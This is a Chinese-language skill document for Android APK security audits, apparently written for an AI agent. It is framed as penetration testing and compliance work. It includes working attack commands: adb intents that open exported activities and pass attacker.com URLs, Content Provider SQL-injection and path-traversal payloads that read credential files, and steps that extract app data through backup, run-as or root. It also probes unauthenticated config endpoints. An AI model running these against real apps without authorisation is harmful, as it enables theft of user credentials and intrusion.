---
name: android-apk-audit
description: 中文触发：APK 安全审计、Manifest 审计、导出组件、Content Provider、备份提取、WebView 漏洞、深链、Drozer、MobSF、MASVS、硬编码密钥、SharedPreferences、本地存储 ｜ APK 安全审计全流程：Manifest 逐项审计、导出组件利用、本地数据提取、网络与存储审计、第三方库与硬编码密钥排查、MASVS 对照。用于 App 渗透与合规评估。
version: 1.2.0
author: BeiCai
license: MIT
revision_date: 2026-11-12
category: android-security
triggers: [APK审计, Manifest审计, 导出组件, ContentProvider, 备份提取, WebView漏洞, Drozer, MobSF, MASVS, 硬编码密钥, 本地存储]
---
# APK 安全审计

> 与脱壳链（01~05）互补：那条链解决「代码看不到」，这条链解决「看得到之后查什么」。
> 加壳 App 先脱壳，未加壳直接从这里开始。

## 何时使用

- App 渗透测试、合规评估、上架前自查
- 需要系统过一遍攻击面（组件、存储、网络、加密）
- 需要 MASVS / MASTG 对照结论
- 找硬编码密钥、越权入口、导出组件

---

## 1. 前置信息收集

```bash
aapt dump badging target.apk | head -20         # 包名/版本/SDK/权限
apktool d target.apk -o out/ -f                 # 资源 + smali
jadx -d out_jadx target.apk                     # Java 源码
```

```bash
# 哈希存档（审计必须留证据）
sha256sum target.apk > target.sha256
```

---

## 2. Manifest 逐项审计

| 检查项 | 命令 / 位置 | 风险 |
|---|---|---|
| `android:debuggable="true"` | `grep debuggable out/AndroidManifest.xml` | 可 attach 调试、读私有数据 |
| `android:allowBackup="true"` | 同上 | `adb backup` 拖走全部数据 |
| **导出组件** | `grep -E 'exported="true"' out/AndroidManifest.xml` | 未授权调用 |
| `android:protectionLevel` 弱 | 搜 `permission` 定义 | 自定权限被滥用 |
| `usesCleartextTraffic="true"` | 同上 | 明文 HTTP |
| `networkSecurityConfig` 宽松 | `out/res/xml/network_security_config.xml` | 信任用户证书 |
| 危险权限 | `INTERNET` `READ_SMS` `SYSTEM_ALERT_WINDOW` 等 | 权限过大 |
| `taskAffinity` + `launchMode` | 搜 `singleTask` / `singleInstance` | 任务劫持 |

```bash
# 一条命令列全部导出组件
python3 - <<'PY'
import re
x = open("out/AndroidManifest.xml", encoding="utf-8", errors="ignore").read()
for tag in ("activity", "service", "receiver", "provider"):
    for m in re.finditer(rf'<{tag}[^>]*>', x):
        s = m.group(0)
        if 'exported="true"' in s:
            name = re.search(r'android:name="([^"]+)"', s)
            print(f"[{tag}] {name.group(1) if name else '?'}")
        elif 'android:exported' not in s and 'intent-filter' in x[m.start():m.start()+600]:
            name = re.search(r'android:name="([^"]+)"', s)
            print(f"[{tag}] {name.group(1) if name else '?'}  (隐式导出，有 intent-filter)")
PY
```

> **隐式导出陷阱**：Android 12 以前，带 `intent-filter` 且没写 `android:exported` 的组件默认导出。
> 很多 App 栽在这。

---

## 3. 导出组件利用

### 3.1 Activity

```bash
# 直接拉起未授权页面
adb shell am start -n com.target.app/.SecretActivity

# 带 extra（很多内部页面靠 extra 区分权限）
adb shell am start -n com.target.app/.WebViewActivity \
  --es "url" "https://attacker.com" \
  --ez "isAdmin" true
```

### 3.2 Service / Receiver

```bash
adb shell am startservice -n com.target.app/.SyncService
adb shell am broadcast -a com.target.app.ACTION_SYNC --ez force true
# 有序广播劫持（高优先级先收到）
adb shell am broadcast -a com.target.app.ACTION_SYNC -p com.target.app
```

### 3.3 Content Provider（最高危）

```bash
# 查询
adb shell content query --uri content://com.target.app.provider/users

# SQL 注入（拼接型 provider）
adb shell content query --uri "content://com.target.app.provider/users" \
  --where "1=1) UNION SELECT * FROM sqlite_master--"

# 路径穿越（文件型 provider）
adb shell content read --uri "content://com.target.app.fileprovider/../../../../data/data/com.target.app/shared_prefs/creds.xml"

# Drozer 自动化
drozer console connect
dz> run scanner.provider.finduris -a com.target.app
dz> run app.provider.query content://com.target.app.provider/users
dz> run scanner.provider.sqltables -a com.target.app
dz> run scanner.provider.traversal -a com.target.app
```

### 3.4 Deep Link / Intent 重定向

```bash
# 看声明的 scheme
grep -A3 'android:scheme' out/AndroidManifest.xml

# 测试
adb shell am start -a android.intent.action.VIEW -d "targetapp://open?url=https://attacker.com"
```

**Intent 重定向链**：导出组件接收 Intent 后，把内部 extra 转成新的 Intent 启动非导出组件 → 绕过 exported 限制。

---

## 4. 本地数据提取

```bash
# (a) 备份（allowBackup=true 时）
adb backup -f back.ab -apk com.target.app
# 转成 tar
( printf "\x1f\x8b\x08\x00\x00\x00\x00\x00" ; tail -c +25 back.ab ) | tar -xvf -

# (b) debuggable=true 时直接 run-as
adb shell run-as com.target.app ls -la /data/data/com.target.app/
adb shell run-as com.target.app cat /data/data/com.target.app/shared_prefs/creds.xml

# (c) root 设备直接读
adb shell su -c "cp -r /data/data/com.target.app /sdcard/dump/"

# (d) 检查点
#   shared_prefs/*.xml    → token、账号、配置
#   databases/*.db        → SQLite（用 sqlite3 打开）
#   files/                → 缓存、密钥文件
#   /sdcard/Android/data/ → 外部存储
```

```bash
sqlite3 databases/app.db ".tables"
sqlite3 databases/app.db "SELECT * FROM users LIMIT 5;"
```

---

## 5. 网络与传输

```bash
# 代理
adb shell settings put global http_proxy 192.168.1.100:8080
# 证书（Android 7+ 需装到系统信任区，或改 network_security_config）
# Magisk 模块：MagiskTrustUserCerts / TrustMeAlready
```

审计要点：

| 项 | 判定 |
|---|---|
| 明文 HTTP | 抓包能直接看到业务数据 |
| 证书校验缺失 | 装自签证书即可解密 |
| SSL Pinning | 需 `android-frida-tactics` 第 4.4 节绕过 |
| 敏感字段未加密 | 密码/token 明文在 body 里 |
| 签名可重放 | 改一个字段重发仍通过 |

---

## 6. 存储与加密

| 检查 | 做法 |
|---|---|
| 敏感数据明文落盘 | 看 shared_prefs / db / files |
| 硬编码密钥 | `grep -rn "key\|secret\|AES\|iv" out_jadx/sources \| head` |
| 弱加密（ECB/DES/固定 IV） | 搜 `Cipher.getInstance("AES/ECB"` `"DES"` |
| Keystore 使用 | `objection -g pkg explore` → `android keystore list` |
| 日志泄露 | 搜 `Log.d/i/e` 里带敏感字段的调用 |

```bash
# 硬编码密钥速查
grep -rnE '"(AES|DES|Hmac|MD5)[^"]*"' out_jadx/sources | head -20
grep -rniE 'api[_-]?key|secret|appkey|token' out_jadx/sources | head -30
```

---

## 7. WebView 审计

| 风险 | 判据 |
|---|---|
| `addJavascriptInterface` | JS 可调 Java（API <17 直接 RCE） |
| `setAllowFileAccess(true)` | file:// 可读本地 |
| `setAllowUniversalAccessFromFileURLs(true)` | file:// 页面可跨域读 |
| `setJavaScriptEnabled(true)` + 加载外部 URL | XSS → RCE 链 |
| `onReceivedSslError` 里 `proceed()` | 证书校验被绕过 |

```bash
grep -rn "addJavascriptInterface\|setAllowFileAccess\|UniversalAccess\|onReceivedSslError" out_jadx/sources | head
```

---

## 8. 自动化工具

```bash
# MobSF（最省事，出报告）
docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf
# 上传 APK → 自动出 Manifest/权限/组件/密钥/证书报告

# Drozer
drozer console connect
dz> run app.package.attacksurface com.target.app
dz> run app.activity.info -a com.target.app -i
dz> run scanner.misc.secretcodes -a com.target.app

# QARK
qark --apk target.apk --report-type html
```

---

## 9. MASVS 对照速查

| MASVS 类别 | 检查重点 |
|---|---|
| **MASVS-STORAGE** | 本地明文存储、备份、日志泄露 |
| **MASVS-CRYPTO** | 弱算法、硬编码密钥、固定 IV |
| **MASVS-AUTH** | 认证绕过、会话管理、生物识别降级 |
| **MASVS-NETWORK** | 明文传输、证书校验、Pinning |
| **MASVS-PLATFORM** | 导出组件、深链、WebView、权限 |
| **MASVS-CODE** | 调试标志、反调试、代码完整性 |
| **MASVS-RESILIENCE** | 加固、反篡改、反分析（对应本包 01~08） |

---

## 10. 完成判据

- [ ] APK SHA-256 存档
- [ ] Manifest 全项检查过（含隐式导出组件）
- [ ] 本地数据已尝试三种提取方式（backup / run-as / root），说明哪种成功
- [ ] 网络侧抓包成功，标注加密与 Pinning 状态
- [ ] 硬编码密钥/弱加密有具体文件+行号
- [ ] 每个发现能说清「怎么复现」，不是"可能存在"
- [ ] 加壳 App 已先走脱壳流程，没有把"看不到代码"当成"没问题"

---

## 11. 配置接口无鉴权（实测高频）

App 启动时拉取的配置接口，**经常没有鉴权**。这是性价比最高的信息收集点：
一次 GET 就能拿到定价、端口映射、运营参数、甚至内部联系方式。

### 11.1 先试这几个端点

```bash
for p in /config /status /version /info /app/config /api/config; do
  curl -s -m 8 -A "okhttp/4.9.0" "http://TARGET:PORT$p" | head -c 300; echo
done
```

### 11.2 典型泄露内容

实测拿到过（脱敏描述）：

| 字段类型 | 价值 |
|---|---|
| `ports` / `endpoints` | **直接给出全服务拓扑**（哪个端口做什么） |
| `pricing` | 业务定价，反推业务模型 |
| `*_on` / `*_limit` 开关 | 功能开关与限流参数 |
| `banned_words` | 风控词库（可反推哪些内容被拦） |
| `min_ver` / `force_code` | 版本门参数（配合 `13` 章 8.3 用） |
| `download_url` / `apk_md5` | 官方分发地址与包指纹 |
| 客服 QQ / 群号 | 运营侧联系面 |
| `sig` 字段 | 配置的 RSA 签名（可验证配置未被篡改，也说明有服务端私钥） |

### 11.3 拿到配置之后做什么

1. **端口映射** → 知道每个端口职责，渗透/测试时不用瞎猜
2. **`min_ver` / `force_code`** → 版本门参数，决定 `versionCode` 抬到多少
3. **`banned_words`** → 风控边界，知道什么会被拦
4. **`sig` 对应的公钥** → 若在 APK 里找到，可验证配置真伪
5. **`download_url`** → 可能是更新包直链（另一个分析入口）

### 11.4 判据

- [ ] 试过至少 6 个常见配置端点
- [ ] 拿到了 `ports`/`endpoints` 类拓扑字段
- [ ] 配置里的版本门参数已用于 `13` 章 8.3 的方案
- [ ] 若配置带 `sig`，已确认对应公钥位置
- [ ] 记录为「只读探测」，未做任何写入尝试
